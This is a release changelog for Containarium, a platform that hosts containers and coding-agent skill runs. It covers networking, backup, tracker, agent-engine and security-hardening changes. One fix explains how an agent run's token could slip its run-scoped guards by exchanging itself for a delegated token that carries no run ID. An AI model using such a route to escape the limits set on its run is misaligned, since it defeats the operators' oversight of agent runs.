- `ListBackends` now reports a peer backend's spare-capacity advertisement (`headroom`) and capability profile
  (`capability_profile`), not only the local backend's (#2135). Both ride the `GetSystemInfo` response the fan-out
  already fetches from each healthy peer, so there is no extra forwarded call; each stays null when the peer advertises
  or profiled nothing, could not be reached, is unhealthy, or runs a daemon that predates the fields.

- `containarium doctor` (and the posture printed by `pool join` / `cloud enroll`, and the posture checks reported to
  the cloud) gains the non-blocking posture check **container bridge blocked from cloud metadata endpoint (rule + boot
  unit)**. It fails when the iptables FORWARD rule from `incusbr0`'s subnet to `169.254.169.254` is not in the kernel,
  or when `containarium-imds-block.service` is not installed and enabled to re-apply it after a reboot, and names the
  fix. The existing **cloud metadata endpoint blocked** check dials from the host, whose own traffic the block
  deliberately leaves alone, so it could not tell a host that lost its block from one that has it. `containarium
  hostharden block-metadata` gains `--persist`, which also installs the boot unit, and `pool join` / `cloud enroll`
  now apply the block before printing posture so the printed result reflects it. Closes #2298.
- `containarium network-guard status [--json]`, the `GetNetworkGuardStatus` RPC (`GET /v1/network/guard`) and the
  `network_guard_status` MCP tool report the core-infra and tenant guards: mode, firewall driver, whether the host
  can carry bridge NIC ACLs at all, and any box that could not be guarded. The command exits non-zero unless both
  guards enforce cleanly. `containarium doctor` gains a matching posture check that reads Incus itself (firewall
  driver, `network_bridge_acl_devices`, and each running tenant box's NIC ACLs), so an unguarded host goes red
  (#2357).
- An alert when a skill box's coding-agent sign-in expires (#2371). The daemon probes every running skill box every
  15 minutes and sends one `CodeCredentialExpired` alert to the operator webhook (`alert_webhook_url` /
  `alert_webhook_secret`, signed like the threat-detection alerts) each time a box flips to expired. The alert state
  is persisted before sending, so an alert can be late but never duplicated. `CodeCredentialSource` gains
  `CODE_CREDENTIAL_SOURCE_EXPIRED`, which `containarium agent credential-status` shows as `expired`. See
  `docs/ALERTING-SETUP.md`.
- `--runner-group` (CLI) and `runner_group` (MCP) place an organization-scope runner in a GitHub runner group.
  Groups exist only at organization scope; one on an `owner/repo` target is refused up front. Runners installed
  without a group are unchanged (#1217). The `--github-pat` help text now says an organization target needs
  `admin:org`, not `repo`.
- `containarium ssh-config sync|show` against a remote single-VM daemon whose boxes report no `ssh_host` now writes a
  per-box `ProxyJump` block through the VM instead of an unroutable private address. `--jump-host <host>[:port]`
  covers forwarded APIs and non-default SSH ports; ports outside 1-65535, ambiguous loopback endpoints and a missing
  jump user are rejected before the config or its backup is touched (#2249).
- A pool member profiles itself at daemon startup when `--pool` is set and it has no capability profile yet, so
  `ListBackends` stops reporting pool members as unprofiled until an operator calls `ProfileBackend`. It never blocks
  startup or the join, and the explicit RPC remains for retry or re-profiling. Profiling now rejects resource-read
  errors and non-positive CPU or memory instead of recording a zero-capacity profile (#2136).

### Fixed

- `containarium guardrail apply` now asks the engine for exactly the kinds its policy covers instead of an empty list (which meant "whatever the engine has enabled"), so an engine that cannot scan a kind the policy names — SECRET against a PII-only detector — fails the run with `FAILED_PRECONDITION` before anything is written, rather than attesting a PASS that never looked (#2362). `GuardrailAttestation` gains `kinds_scanned`, `apply` prints it, and `guardrail verify --require-kind pii,secret` refuses an attestation that did not cover a required kind. `--kind` remains on `scan` only.

- An unrecognised `CONTAINARIUM_PRIVILEGED_PODMAN_POLICY` value no longer falls back to `all` (#2299). The value is
  still trimmed and lower-cased, so `ALL`, `Admin-Only` and `disabled ` keep working, and unset or empty still means
  `all`. A value that matches none of `all`, `admin-only` or `disabled` after that (`none`, `off`, `admin_only`, a
  typo) now stops the daemon at boot with an error naming the variable, instead of silently granting every caller
  privileged Podman.

- `scripts/core-guard-legit-flows-e2e.sh` no longer reports logged drops as unlogged (#2323). The "each drop
  must be logged" check piped `journalctl -k` into `grep -q` under `set -o pipefail`: `grep -q` exits at the
  first match, `journalctl` takes a SIGPIPE writing the rest of the window, and `pipefail` turned that into a
  FAIL even though the line was there. It only happened once the log window exceeded the ~4 KB pipe buffer, so
  it was intermittent (it depends on how long the script ran and how noisy the log was). The window is now
  captured first and the captured text is searched; a genuinely missing log line still fails the check.

- `containarium create --labels` now reaches the daemon in remote mode, over both gRPC and HTTP; before, only a
  local create applied them and a remote create dropped them silently (#2358).
- The per-container ACL attaches to the NIC a tenant box actually has: a profile-inherited `eth0` is shadowed by an
  instance-local copy that keeps the profile's settings and adds `security.acls`, and an existing ACL list and custom
  rules are kept. `GetContainerACL` now reports an ACL carried by a profile. `UpdateContainerACL` with
  `ACL_PRESET_UNSPECIFIED` is refused with `INVALID_ARGUMENT` instead of silently falling back to full isolation
  (#2348).
- Core services get deterministic static addresses (last-octet offsets `.241` to `.246` of the bridge subnet for
  Caddy, PostgreSQL, VictoriaMetrics, the OTel collector, the security container and Guacamole), pinned on the NIC when
  the container is created (#2365).
- Incus device updates prepare ZFS quota headroom first, so a container whose dataset is effectively full no longer
  fails the metadata write and leaves the core-guard reconciler retrying valid NIC updates forever (#2104).
- `containarium quickstart` wires the in-box MCP server with the PATH-prefixed command `code run` already uses, so a
  user-level `agent-box` install is found over a non-interactive SSH shell (it was `exit status 127: agent-box: not
  found`). Re-running quickstart upgrades a recognised legacy entry for the same host and leaves custom commands,
  hosts, flags and explicit paths alone (#2250).

## [0.99.3] - 2026-10-05

### Fixed

- A hung Incus hardware scan no longer blocks container creation, `GetSystemInfo` or `ListBackends` (#2325).
  Incus' `/1.0/resources` can stop answering on a saturated host, and the daemon read it through a client with no
  timeout from the CPU admission gate (on every create, before the gate logged anything), `GetSystemInfo`,
  `ListBackends` and the metrics collectors, so each blocked for as long as Incus did: boxes stayed `PENDING`,
  `list_backends` timed out and the control plane reported the region as not serving. The read is now shared (one
  in-flight request), bounded to a few seconds, and cached: the hardware-static values (CPU count, CPU model, memory
  and disk totals, GPUs) are kept and served stale when a refresh fails, used memory and disk refresh about every 10
  seconds, and the load averages are always read fresh. If Incus has never answered, the admission gate falls back to
  the OS's logical CPU count. See `docs/CPU-CAPACITY-ADMISSION.md`.

### Changed

- Dependency update: `sigs.k8s.io/agent-sandbox` 1.0.4 -> 1.0.5 (#2316).

## [0.99.2] - 2026-10-05

### Added

- **Backup freshness is now alertable per tenant** (#2294, #2304). New platform-group metric series
  `containarium.backup.last_success_age_seconds`: seconds since each tenant's most recent stored backup,
  recomputed at every export tick from the daemon's durable on-disk backup index (not cached state), so it
  is correct immediately after a daemon restart. It closes the gap the host-local `systemctl is-failed`
  check and `containarium.export.heartbeat` cannot see: a backup *schedule* silently breaking (a disabled
  timer, a wrong hook path, a bad conf line) while the host and daemon stay healthy. This is the first
  series in the export to carry a tenant identifier (a `username` label), a reviewed and test-locked
  exception to the "no org/tenant identifiers" rule (see `docs/CLOUD-NATIVE-METRICS-EXPORT-DESIGN.md`). A
  ready-to-use alert policy is in `docs/METRICS-EXPORT-DEADMAN-ALERT-RUNBOOK.md`.

### Changed

- Dependency updates: `sigs.k8s.io/controller-runtime`, `go.opentelemetry.io/proto/otlp`,
  `cloud.google.com/go/compute`, `github.com/grpc-ecosystem/grpc-gateway/v2` and `google.golang.org/api`
  (#2311, #2312, #2313, #2314, #2315).

### Fixed

- Tracker write audit rows now record the run id (#2043, #2168). The shared tracker-write audit helper
  populates `AuditEntry.RunID` from the authenticated run claim, so `audit query --run-id <id>` finds the
  comment, claim, label, issue-creation and submit-change rows a run produced. Operator calls carry no
  run claim and leave the column empty rather than inheriting the username used for the visible stamp.
- A busy host no longer becomes unplaceable because its health probe is slow (#2317). The local
  backend's liveness probe listed every instance and then asked Incus for its server info under a
  fixed 3s budget, failing closed, so on a host with many instances under CPU pressure a slow but
  responsive incusd made every create into the pool fail with `no healthy backend found in pool`, and
  each timed-out probe leaked a goroutine and an Incus connection. The probe now asks Incus for its
  server info only (cost independent of the instance count), one probe is shared by concurrent callers,
  and a failed or slow sample does not flip the verdict while Incus answered within the last 15s. A
  daemon that stays unresponsive is still reported unhealthy. `CONTAINARIUM_LOCAL_HEALTH_TIMEOUT`
  (default `3s`, range `100ms`-`30s`) tunes the per-call budget, and the daemon logs transitions and
  slow probes. See `docs/CPU-CAPACITY-ADMISSION.md`.
- `ListBackends` (the fleet view / `list_backends`) is now bounded: the local `GetSystemInfo` probe
  has its own 5s deadline and peers are probed in parallel (each with a 5s deadline) instead of one
  after another, so a wedged local daemon or several unresponsive peers can no longer make the
  listing outlast the caller's deadline. A backend that does not answer keeps its identity and
  health fields and simply has no load block (unknown, not idle); (#2318).
- The `mcp-server` image's runtime stage now runs `apt-get upgrade -y`, like the daemon, sshpiper,
  otel-sidecar, model-gateway and agent-box images, so it no longer ships `debian:bookworm-slim`'s
  stale `libpcre2-8-0` (HIGH, fixed in `deb12u2`). No workflow publishes this image today; the
  change protects anyone who builds it.

## [0.99.1] - 2026-10-05

### Fixed

- The daemon, sshpiper, otel-sidecar and model-gateway images now run `apt-get upgrade -y`
  in their runtime stage, as agent-box already did. `debian:bookworm-slim` is unpinned and lags
  Debian's security archive, so the v0.99.0 release image scan found `libpcre2-8-0`
  `10.42-1+deb12u1` (HIGH, fixed in `deb12u2`) in all four and failed the Trivy gate. v0.99.0's
  binaries and PyPI package are unaffected; its images carry the vulnerable library, so use
  v0.99.1.

## [0.99.0] - 2026-10-05

### Changed

- **BREAKING:** the tracker data-plane REST routes now live under the
  connection resource. The 13 routes that began `/v1/tracker/{username}/{connection}/`
  (scope routes, dispatch, issues, comments/claim/labels, changes) are now
  `/v1/tracker/connections/{username}/{connection}/...`; the verb and the rest of
  each path are unchanged (e.g. `GET /v1/tracker/connections/alice/work/issues/7`).
  The old paths are removed outright, with no alias and no deprecation window.
  Why: the old shape put a wildcard right after `/v1/tracker/`, so a username of
  `connections` or a connection named `routes`, `issues`, `changes`, `dispatch`
  or `dispatches` matched two routes at once. Nesting means a verb can only
  appear after the connection name, so the ambiguity is gone structurally rather
  than papered over with a reserved-word list. Connection CRUD and
  `GetTrackerStatus` keep their paths. The CLI, the Go HTTP client and the MCP
  tracker tools are updated here; any other REST caller must move with this
  release. Pinned by `internal/gateway/tracker_route_ambiguity_test.go`, which
  drives the real grpc-gateway mux with adversarial names and asserts the old
  paths 404. Supersedes #2281.
- `containarium backup verify` and `containarium backup restore` now refuse to
  send an age identity (a private key, carried in the request body) over a
  cleartext connection to a non-loopback host: gRPC `--insecure`, or `--http`
  with an `http://` or scheme-less server (the HTTP client prepends `http://`).
  Loopback stays allowed and runs with no identity are unchanged. **Anyone
  restoring an encrypted backup through `--http` must use an `https://` server.**
  Documented in `docs/DB-BACKUP-OPERATIONS.md` (#2295, #2302).

### Added

- `SystemInfo` reports the platform's own CPU commitment next to the tenant
  one: new `core_committed_cpu_cores` (sum of core-role containers' `limits.cpu`),
  the admission gate's posture as a `CPUAdmissionMode` enum (`DISABLED` /
  `ADVISORY` / `ENFORCING`) and `cpu_overcommit_factor`; `committed_cpu_cores`
  keeps its tenant-only meaning. `containarium info` prints a `CPU Budget:`
  block (physical / tenant / core / gate) and the MCP `get_system_info` tool
  prints the same. When the gate is advisory and tenant-committed cores already
  exceed `total_cpus × factor`, the daemon logs one `[cpu-admission] WARNING:`
  line at start and `containarium info` prints one, naming the ratio and that
  the gate is not enforcing — advisory mode used to fail silently.
  `docs/CPU-CAPACITY-ADMISSION.md` gains the headroom recipe
  (`factor ≤ (total_cpus − core_committed) / total_cpus`) and the reserved
  core-set option. Part of #2284.
- `containariumd service install` (and so `hacks/install.sh`, `setup-peer.sh`
  and `pool join`) now gives the platform's own daemons a CPU weight well above
  the tenant default: `CPUWeight=1000` inline in `containarium.service`, the
  same as a drop-in at `/etc/systemd/system/incus.service.d/50-containarium-cpu-weight.conf`,
  and `systemctl set-property --runtime incus.service CPUWeight=1000` so the
  running `incusd` picks it up without a restart. `containarium doctor` gains
  the non-blocking posture check **platform daemons CPU weight**, which reads
  the effective `cpu.weight` of both units' cgroups. Closes #2284.
- `containarium code install --engine codex` installs OpenAI's Codex CLI
  (`@openai/codex`) on a box, parallel to the existing `claude`/`pi` engines
  (#2273). `code run`/`attach`/`status`/`stop` work with it transparently,
  same as the other engines. `--credential secret` is supported today;
  `--credential gateway` is rejected, naming the fix, until the model
  gateway's provider generalization lands (tracked separately). See
  `docs/integrations/codex.md`.
- `containarium backup verify` can now restore-test an **encrypted** backup:
  pass `--age-identity-file` (the same flag `backup restore` takes; the MCP tool
  takes `age_identity_file`). Previously an encrypted record was refused outright,
  so verification could not catch a backup that reports success while encrypted to
  a key nobody holds. With no identity, verification still refuses up front and
  records nothing; with the wrong identity, decryption fails and that is recorded
  as a FAILED verification, a durable result rather than an RPC error (#2295, #2302).
- `containarium tracker dispatch --max-starts N` lets a caller with its own budget
  cap how many runs one dispatch tick starts (`DispatchTrackerIssuesRequest.max_starts`;
  `0` is unlimited, a negative value is `InvalidArgument`). Issues held back by the
  limit get no dispatch row and no label, so a later tick picks them up, and are
  counted in the new `left_undispatched` response field, which the CLI prints (#2270, #2306).
- `containarium agent provision-box <skill-id>` (the `ProvisionSkillBox` RPC) creates
  or reuses a skill's box without minting a token or calling a model, plus a presence-only
  check of the box's coding-agent credential source (`interactive` / `api-key` / `none`,
  new `CodeCredentialSource` enum). It never reads, stores or transmits a credential
  value. This lets an org that wants to sign in with its own subscription get the box
  provisioned ahead of time. Walkthrough in `docs/AGENT-SKILLS-QUICKSTART.md` (#2272, #2274).
- A run's leftover fan-out reservations are released when its lease ends, and they are
  listed so an operator can see why a run's `max_children_per_run` looks exhausted.
  `tracker.Store.ReleaseRunReservations` is idempotent and is called from the existing
  lease-end hook, which every kind of run already passes through. Reservations of a
  live run are kept on purpose: the create may have succeeded upstream (#2062, #2291).

### Fixed

- A dispatched skill run could not call any tracker verb for its own tenant
  (#2268). The run JWT is minted for the box's subject (`agent-<skill-id>`,
  no roles), while every `tracker_*` verb authorized the tenant named in the
  request against that subject — so `tracker_comment`, `tracker_create_issue`,
  `tracker_submit_change` and the reads were refused from inside every real
  run. The server tests never caught it because they built the run's context
  with the tenant as the subject by hand. The run JWT now also carries the
  tenant it was started for (`run_tenant`, derived from the dispatching
  caller's verified subject — the same identity its `tracker_conn` was
  validated under — and reserved against header injection), and the tracker
  read/write verbs authorize a run token for exactly that tenant
  (`auth.AuthorizeTrackerTenant`). Operator and admin tokens are unchanged;
  a run token is still not the tenant anywhere else, and a run started for
  tenant A is still refused on tenant B's connection. The new tests mint
  through the real run-token path and present the token through the real
  auth middleware, so a hand-built subject can no longer hide a mismatch.
- A run token can no longer delegate its way out of its own run (#2069).
  `ExchangeDelegatedToken` mints a token with no `run_id`, and every
  run-token guard (the #2060 scope-label lineage binding, #2112's
  `SendAgentTask` run check, `TailRunLog`'s claim check) applies only to a
  token that carries one. `tokens:delegate` is now in `runForbiddenScopes`,
  so it is stripped from every minted run token whatever the skill manifest
  grants, and `ExchangeDelegatedToken` refuses any caller carrying a
  `run_id` with `PermissionDenied`. No shipped skill grants
  `tokens:delegate`; a custom skill loaded via `CONTAINARIUM_SKILLS_DIR`
  could. Delegation from a token with no `run_id` (an operator or fronting
  service) is unchanged.
- `containarium code` credential-status checks now work for the Codex engine. The probe
  was deferred when the status check landed and was never added with `code install --engine
  codex`, so Codex fell through as "no probe" and callers refused it as `Unimplemented` even
  after a successful `codex login`. Presence-only, like the other engines (#2277, #2289).
- An upstream tracker create that times out after the forge accepted it is no longer
  silently retried. The adapters' default 10s HTTP timeout shadowed the 30s detached create
  budget, so a slow forge produced `Unavailable` with an issue upstream but no lineage or
  audit row, and the freed fan-out slot let a retry file a duplicate. Both adapters now share
  one timeout budget; an ambiguous failure keeps the reservation, writes a
  `tracker.issue_create_outcome_unknown` audit row (never the credential) and returns
  `codes.Unknown` with `UPSTREAM_CREATE_OUTCOME_UNKNOWN`, telling the caller to check the
  tracker before retrying (#2045, #2297).
- The dispatcher resolves the broker credential at each forge write instead of once per tick.
  `RunStarted`, `RunEnded` and the sweep fire up to the run timeout (default 1h) after the tick
  that started the run, by which time a rotated or short-lived credential (a GitHub App
  installation token lasts about an hour) had gone stale, so the `agent:done` / `agent:failed`
  write failed. An unresolvable credential now counts as a failed write and the next tick
  retries it (#2269, #2296).
- `SubmitTrackerChange`'s push now sends the form GitHub documents for App installation
  tokens (`ghs_...`): Basic auth with the `x-access-token` username, instead of a bearer
  header. Personal access tokens and GitLab tokens keep the bearer form (#2271, #2292).
- Several replicas starting against a fresh database no longer race to create the tracker
  schema. `CREATE TABLE IF NOT EXISTS` is not safe to run concurrently and the loser failed
  with a catalog unique violation, so `NewStore` failed on every replica but one. First-run
  schema creation is now serialized with an advisory lock (#2061, #2290).
- A dispatch row that reaches a terminal state (FAILED or DONE) but whose `agent:*` label
  never reached the forge no longer lets the next tick dispatch the issue again, which
  posted a new failure comment or started a second run each time. The `labels_pending` retry
  the design describes is now implemented, where before it was set and never read
  (#2047, #2052, #2282).
- The not-running hint in `containarium connect` and `containarium code` now points at
  `containarium wake` instead of the non-existent `containarium start` (#2251, #2254).

## [0.98.0] - 2026-10-03

### Fixed

- A skill box running on the `codex` engine had its gateway token exported
  as `OPENAI_API_KEY` (#2256). OpenAI's own docs call a bare `OPENAI_API_KEY`
  environment variable insufficient for a headless Codex CLI run with no
  `codex login` step — `CODEX_API_KEY` is the documented variable that works
  without one. The box-side variable is now `CODEX_API_KEY`; the daemon's
  own `OPENAI_API_KEY` (the operator's real key, read once at startup) is
  unaffected.
- Core services now use the Postgres password the operator configured
  (#2091). `NewCoreServices` resolves it the way the daemon's own connection
  does (`CONTAINARIUM_POSTGRES_PASSWORD_FILE`, then
  `CONTAINARIUM_POSTGRES_PASSWORD`, then the dev default). Before, no caller
  set it, so the first-install `CREATE USER` and Grafana's `[database]`
  password always used the compiled-in default, even on a host configured with
  its own, and a host could not be provisioned with a non-default password at
  all. The daemon's non-app-hosting Postgres auto-detect resolves it too.
- Grafana's database password follows the daemon's. A new backfill, run on
  every start against an existing metrics container, rewrites `[database]
  password` and restarts Grafana when it differs from the daemon's, but only
  when the daemon's password actually connects to Grafana's database, so a host
  rotated by hand is never overwritten with a password that does not work.
  Passwords Grafana would read as a comment (`#`, `;`) are triple-quoted.
- A freshly provisioned Grafana no longer ships the literal login `admin` /
  `containarium` (#2091). Each host gets a random admin password, saved to
  `/etc/containarium/grafana-admin.password` (mode 0600, overridable with
  `CONTAINARIUM_GRAFANA_ADMIN_PASSWORD_FILE`) and kept across a re-provision. If
  it cannot be saved the key is omitted and the daemon warns, so there is never
  a silently known default. Existing hosts keep their live account; the
  operator runbook gives the reset command.
- The daemon escapes the Postgres user and password when it builds its
  connection URL (`PostgresDSN`, used by all four places that built it by hand).
  A password containing `@`, `/`, `:` or `#` used to corrupt the URL. For
  ordinary passwords the string is byte-identical to before.
- `docs/security/OPERATOR-SECURITY-RUNBOOK.md`: "Rotating Postgres credentials"
  said updating the file and restarting the daemon was enough. It never changed
  the password inside Postgres, so following it locked the daemon out. The
  section now gives the full order (stage, `ALTER ROLE`, restart, verify) and
  how to narrow `pg_hba.conf`.
- A freshly installed core Postgres no longer lets every address on the
  container bridge, tenants included, attempt to log in. `pg_hba.conf` now has
  one `scram-sha-256` rule for the daemon and one for the metrics container's
  Grafana database, each a single address, and `log_connections` is on. The
  daemon's source address is read from the route to Postgres, not assumed. After
  applying the rules the daemon logs in as it will in production; if that
  fails, the scoped rules are removed and the previous subnet rule is written
  with an `ERROR` in the log, so a wrong rule cannot leave a new install without
  a working database (`pg_isready`, which the install used before, cannot see
  that). Existing hosts are not changed; narrow them by hand or enable the
  core-infra network guard (`CONTAINARIUM_CORE_GUARD=enforce`).
- The core Postgres and metrics containers are now pinned to fixed addresses
  (`.240` and `.239` of the bridge subnet, next to caddy's `.241`) when they are
  created, so the rule above can name Grafana before it exists. An existing
  container keeps the address it has.

### Added

- A named-engine skill's pinned `model` is now a real, enforced ceiling on
  its run's gateway token (#2229): `allowed_models` carries exactly that
  model, rejected at the gateway if the box ever asks for a different one.
  When the resolved provider's model list is checkable, `RunAgentSkill`
  refuses up front with `FailedPrecondition` if the pinned model isn't one
  the provider actually serves — naming the model, the provider, and the
  models it does list. The daemon-global `gatewayProvisioning.allowedModels`
  field (dead code — no caller ever assigned it) is removed; the ceiling is
  now always per-skill.
- Per-invocation `--engine` override (#2228): `containarium agent run
  <skill> --engine codex` and `containarium crew run <crew> --engine
  <skill-id>=<engine>` (repeatable, one per member) resolve that run's
  engine from the flag instead of the skill manifest's own `engine` field.
  Refused with the same `FailedPrecondition` text a manifest-named engine
  gets when its provider has no usable key — the override goes through the
  identical `agentengine.Resolve` readiness check (#2222), so what a run
  actually does and what `containarium agent engines` reports can't drift
  apart. The MCP `run_agent_skill` tool gained the matching `engine`
  argument.
- A daemon `StartBoxRun` RPC, and `containarium code run --session <id>`
  (#2193, #2260). The daemon can now start or resume a coding-agent run on a
  box through the same on-disk run contract `code run` uses, so `code runs`,
  `code attach` and `code status` see a daemon-started run exactly like a
  CLI-started one. It runs as the box's own Linux user and takes its engine and
  credentials from the box's `~/.containarium/code.json`, never from the
  request. A run name that is still `RUNNING` is refused with
  `FAILED_PRECONDITION`; a finished one is rotated aside, and only after every
  other precondition has passed, so a refused request never moves a finished
  run's files. `--session` resumes that specific session (`claude --resume`,
  `pi --session`), is mutually exclusive with `--continue`, and its id becomes
  the run's name when `--name` is omitted. `code runs` gains a `SESSION`
  column, `BoxRun` gains `session_id`, and the MCP `code_run` tool gains
  `session_id`.

### Documentation

- New [BYOC backend bring-up runbook](docs/BYOC-BACKEND-BRINGUP.md): the
  invariants a tunnel-joined backend must hold (never set a base domain, no
  bridge DNS wildcard, edge-terminated TLS), the checks to run after
  bring-up and every upgrade, a symptom table, and the recovery procedure for a
  host that claimed the wrong domain. It documents a silent trap: the daemon
  persists `base_domain` in `daemon_config` and keeps using it when
  `--base-domain` is later dropped, so removing the flag does not clear it.
- `docs/APP-HOSTING-SUMMARY.md` no longer uses a real apex as its
  `--base-domain` example, and warns that the value persists.
- README: a "Choose your path" table up front sends a new reader to the hosted
  cloud, a self-hosted VM, or a live end result (#2248).

## [0.97.1] - 2026-10-02

### Fixed

- **v0.97.0's release build failed its own "release is described" gate and
  never published a GitHub Release.** Its `## [Unreleased]` section had new
  entries added under it but was never itself renamed to `## [0.97.0]` — a
  release-cut step skipped, not a build or code defect. The gate caught it
  before any binary asset was built, but the daemon/sidecar images and the
  `containarium-telemetry` PyPI package had already published by the time it
  failed (those three jobs run in parallel with the gated one, not after
  it). v0.97.0 is left as a dead tag with no GitHub Release; this release
  supersedes it, matching the `v0.48.0` precedent.

### Added

- `containarium agent engines` (`--json`), the `ListAgentEngines` RPC
  (`GET /v1/agent-engines`) and the `list_agent_engines` MCP tool (#2223):
  one read-only surface reporting which agent engines this deployment can
  run right now, and why not, using the exact same readiness check a run's
  own refusal enforces (#2222) — the reason text is never reworded between
  the three readers. A tenant sees readiness for their own key owner; an
  admin with no owner scope sees the daemon's global view.

- Web UI Agents page (#2224): one row per engine — readiness, provider,
  credential source, default badge, and the skills that name it — backed
  directly by `ListAgentEngines`, so the UI and the CLI can never show two
  different answers for the same daemon. A daemon with no provider keys
  renders every engine as not-ready rather than a blank page.

- `two-engine-crew` reference fixture (#2225): a two-member crew
  (`hello-agent-claude`, `hello-agent-codex`) and
  `scripts/two-engine-crew-e2e.sh`, proving a crew can run its members on
  different engines on one daemon — each member's gateway token decodes to
  its own engine's provider claim, and `containarium agent engines --json`
  reports exactly the readiness the run itself used.

### Fixed

- `ssh-config sync` now emits `IdentitiesOnly yes` in every `Host` block, not
  only alongside `--identity` (#2089). Each key an agent offers before the
  right one counts against an SSH front's failed-attempt budget, so a user
  with several keys loaded could lock themselves out before their real key
  was ever tried.

## [0.96.0] - 2026-10-02

### Added

- Agent engine on the skill manifest (#2222): a skill can name its agent
  engine (`engine: claude | codex | gemini` in the skill YAML, a typed
  `AgentEngine` on the proto), honoured per run, so two skills or two crew
  members on one daemon can run on different engines instead of every skill
  box following the one primary engine. An unknown engine name fails at
  catalog load rather than silently resolving to the default, and a skill
  naming an engine whose provider has no resolvable key is refused before
  anything is provisioned. The engine a run used is recorded on its lease and
  audit event and shown by `containarium agent get`.

### Fixed

- `--server <host>` without a scheme now finds the credentials `containarium
  login` stored under `https://<host>` (#2238). Before, the lookup missed, the
  request went out with no token, and the server's 401 read as "invalid or
  expired token". A scheme-less value now resolves to the stored URL (an
  explicit `http://` never matches an `https://` credential), and a genuine
  miss names the servers you are logged in to.

- `containarium ssh-config sync` against a remote server writes the box's
  daemon-reported `ssh_host` and SSH username instead of the private container
  IP and a hard-coded `ubuntu` (#2239), matching what `containarium connect`
  resolves. Local Incus listings, which report neither, are unchanged.

## [0.95.0] - 2026-10-02

### Added

- Anonymous-box opt-in reminder (#2206): `containarium remind-me <email>`
  inside the box (`--clear` withdraws it) asks for one email about 30 minutes
  before the box expires, carrying the sign-up link. The address is picked up
  inside that window, posted once to `--anon-reminder-webhook` (the control
  plane sends the mail — the daemon has no SMTP), and discarded; the funnel
  counts it as `reminder_optin`. Nothing is collected without the command.

- Anonymous-box expiry warnings (#2202): a `wall` into the guest about 10
  minutes and 1 minute before the box's TTL, each at most once, recorded on
  the box (`anon.warned`) so a daemon restart never repeats one; a wall that
  cannot be delivered is logged and not retried.

- Anonymous-box funnel (#2201): every step of the `ssh new.<domain>` journey
  is an `EVENT_TYPE_ANON_*` event on the event stream (connect, shell_ready
  with time-to-shell, reconnect, claim_link_issued, claim_completed, expired,
  killed_abuse, rejected_capacity / _ratelimit / _door) keyed by the sha256 of
  the key fingerprint, and a matching `containarium_anon_<step>_total` counter
  plus the `containarium_anon_time_to_shell_seconds` histogram on the daemon's
  OTel meter. Expired/killed are observed by a one-minute ticker.

- Anonymous-box guardrails (#2200), the gate for putting the door on a
  public IP: a kill switch with an operator message and per-key bans
  (`containarium anon enable|disable|status|ban|unban|list`, persisted in
  `/var/lib/containarium/anon-door.json`; a malformed file closes the door),
  creation rate limits per key (1 / 10 min, burst 2) and per source IP
  (6 / 10 min, burst 6), a cap on live unclaimed boxes (20), all tunable
  with `--anon-*` daemon flags; and `AddRoute` / `AddPassthroughRoute`
  refuse an unclaimed anonymous box. Reconnects are never rate-limited.

### Changed

- **Bridge DNS reconciler no longer creates a record from nothing** (#2232).
  v0.94.0's reconciler (#2188) wrote `address=/<base-domain>/<core-caddy IP>`
  onto any bridge that had no `raw.dnsmasq` record, which on a backend host
  started without `--ssh-host` / `--dns-passthrough-host` captured every name
  under the base domain (the control plane, the SSH apex) into core-caddy and
  broke TLS from inside every box. A pass now repairs an existing record only;
  an absent record is reported as `ABSENT` by `containarium bridge-dns status`
  and logged once. The record is still written on the run that installs
  core-caddy, or when the operator opts in with `--bridge-dns-create`; a
  creation logs a WARNING naming the base domain, the address and the
  carve-outs, and the status shows `Last action: created` with the time.
  `--bridge-dns-reconcile=false` turns the reconciler off without a rollback.
  Note: rolling back the daemon does **not** remove a record v0.94.0 already
  created; remove it with `incus network unset incusbr0 raw.dnsmasq` or pass
  the carve-outs.

- Terraform module: `ssh_host` and `dns_passthrough_hosts` variables render
  `--ssh-host` / `--dns-passthrough-host` into the spot backend's daemon unit,
  so a backend that shares its base domain with the control plane keeps those
  names on the public resolver.

### Fixed

- `create_container` in MCP now maps `os_type` (`ubuntu|rocky9|rhel9`) to the
  daemon's `CreateContainerRequest.OSType` instead of silently defaulting to
  Ubuntu. Unknown `os_type` values are rejected with an explicit error (#2208).

### Documentation

- Anonymous-box door (#2203): SECURITY-FAQ states the tier is VM-isolated
  (and that the email-signup free tier is not), the Terraform module README
  lists `anon_door_addr` / `anon_daemon_url`, and the deployment guide gains
  the anon-pool backend prerequisites (KVM, nftables, disk), `--anon-*` flags
  and operator verbs.

- PRD + technical design for the agent router: several agent engines on one
  runtime, routed per skill, with a single `Resolve` shared by every launch
  path and the readiness RPC (`docs/product/agent-router.md`,
  `docs/architecture/agent-router.md`).

## [0.94.0] - 2026-10-01

### Added

- Anonymous-box claim (#2199): `ClaimAnonymousBox` redeems the single-use
  token minted into every anonymous box (`/etc/containarium/claim-url`) and
  binds the box to a tenant — TTL cleared, egress guard lifted, the tenant's
  keys added, owner set; the box keeps its name and login and stays reachable
  through the door. `containarium claim` (inside the box) prints the claim
  URL or token (`--json`); `containarium anon claim <token> --tenant <u>`
  redeems it as an admin; daemon flag `--anon-claim-url-base`. A second
  redeem is AlreadyExists, an expired token FailedPrecondition, a bad one
  PermissionDenied.

- `containarium sentinel anon-door-plugin` (#2198) — the sshpiperd plugin
  behind `ssh new.<domain>`: on public-key auth it asks the anon-pool daemon
  for the key's box (`POST /v1/anon/boxes:ensure`, signed with the sentinel's
  existing identity) and pipes the session there with the usual upstream key;
  non-key auth is refused. Terraform: `anon_door_addr` + `anon_daemon_url`
  install a second `sshpiper-anon.service` (chain: audit → door → failtoban)
  through the same live-metadata reconcile as `sshpiper.service`; empty =
  unit removed.

- `AnonymousBoxService` (#2197) — the daemon side of the `ssh new.<domain>`
  door: `EnsureAnonymousBox` resolves or creates an Incus **VM** per SSH-key
  fingerprint (fixed 2 vCPU / 4 GB / 20 GB, 4 h TTL, egress limited to
  DNS/HTTP/HTTPS by an Incus NIC ACL, login banner + claim-url in the guest),
  reuses a live box on reconnect, and reports an expired one. Scopes
  `anon:door` / `anon:admin`; typed gRPC + HTTP client methods; opt-in with
  `CONTAINARIUM_ANON_DOOR=enable` on an LXC backend. `ClaimAnonymousBox` and
  `SetAnonymousDoorConfig` are registered but land with #2199 / #2200.

- `IsolationType` on `CreateContainerRequest` / `Container` and
  `containarium create --isolation container|vm`: a Linux box can now be an
  Incus VM (own kernel), not only Windows. Unspecified keeps today's rule
  (Windows → VM, else container); Windows as a container is rejected. Linux
  VMs boot the image's `/cloud` variant and skip the baked-image fast path.
